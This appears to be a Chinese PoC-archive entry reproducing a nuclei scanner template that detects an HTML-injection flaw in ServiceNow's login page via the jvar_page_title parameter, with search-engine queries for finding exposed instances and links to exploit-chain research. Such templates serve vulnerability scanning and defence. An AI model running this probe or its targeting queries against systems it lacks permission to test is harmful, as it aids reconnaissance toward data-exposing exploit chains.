---
title: 'servicenow-title-injection: Service Now - Title Injection'
cve: ''
severity: 高危
type: ''
vendor: servicenow
product: Service Now
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/servicenow-title-injection.yaml
biupoc_url: https://poc.biu.life/ti/1wBptaKa75C9aSqGhZ3JfmCiVUiRmo7wXduzaIsfSqhZ_S-Gn0nZFwJicfKNaAUx44wytAC_XXh4k3Fead58PXQJbr8
references:
- https://pentest-tools.com/vulnerabilities-exploits/servicenow-incomplete-input-validation_22958
- https://github.com/Praison001/CVE-2024-4879-ServiceNow
- https://www.deepwatch.com/labs/attackers-exploit-chain-of-vulnerabilities-in-servicenow-to-dump-user-list/
- https://www.assetnote.io/resources/research/chaining-three-bugs-to-access-all-your-servicenow-data/
- https://support.servicenow.com/kb?id=kb_article_view&sysparm_article=KB1645154
- https://www.exploit-db.com/exploits/52410
- https://github.com/projectdiscovery/nuclei-templates/issues/10270
---

# servicenow-title-injection: Service Now - Title Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1wBptaKa75C9aSqGhZ3JfmCiVUiRmo7wXduzaIsfSqhZ_S-Gn0nZFwJicfKNaAUx44wytAC_XXh4k3Fead58PXQJbr8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Service Now
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: servicenow-title-injection

info:
  name: Service Now - Title Injection
  author: DhiyaneshDk
  severity: high
  reference:
    - https://www.assetnote.io/resources/research/chaining-three-bugs-to-access-all-your-servicenow-data
  classification:
    cpe: cpe:2.3:a:servicenow:servicenow:*:*:*:*:*:*:*:*
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    vendor: servicenow
    product: servicenow
    shodan-query:
      - http.favicon.hash:1701804003
      - http.title:"servicenow"
    fofa-query:
      - icon_hash=1701804003
      - title="servicenow"
    google-query: intitle:"servicenow"
  tags: cve,cve2024,servicenow,injection,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/login.do?jvar_page_title=<style><foo>Injected Title</foo></style>"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title><style><foo>Injected Title</foo></style></title>'

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 490a004630440220653889c274245a8b17bef8dcb2f4da468d1c00a778566e5bbfa6ac637434cd2e02202f58f6f595584120961e7eeb6a64e9baf5e732cee812faee3337264d8a609fc4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_servicenow-title-injection-service-now-title-injection.yaml`](../../pocs/2025/2025_servicenow-title-injection-service-now-title-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/servicenow-title-injection.yaml
- https://pentest-tools.com/vulnerabilities-exploits/servicenow-incomplete-input-validation_22958
- https://github.com/Praison001/CVE-2024-4879-ServiceNow
- https://www.deepwatch.com/labs/attackers-exploit-chain-of-vulnerabilities-in-servicenow-to-dump-user-list/
- https://www.assetnote.io/resources/research/chaining-three-bugs-to-access-all-your-servicenow-data/
- https://support.servicenow.com/kb?id=kb_article_view&sysparm_article=KB1645154
- https://www.exploit-db.com/exploits/52410
- https://github.com/projectdiscovery/nuclei-templates/issues/10270
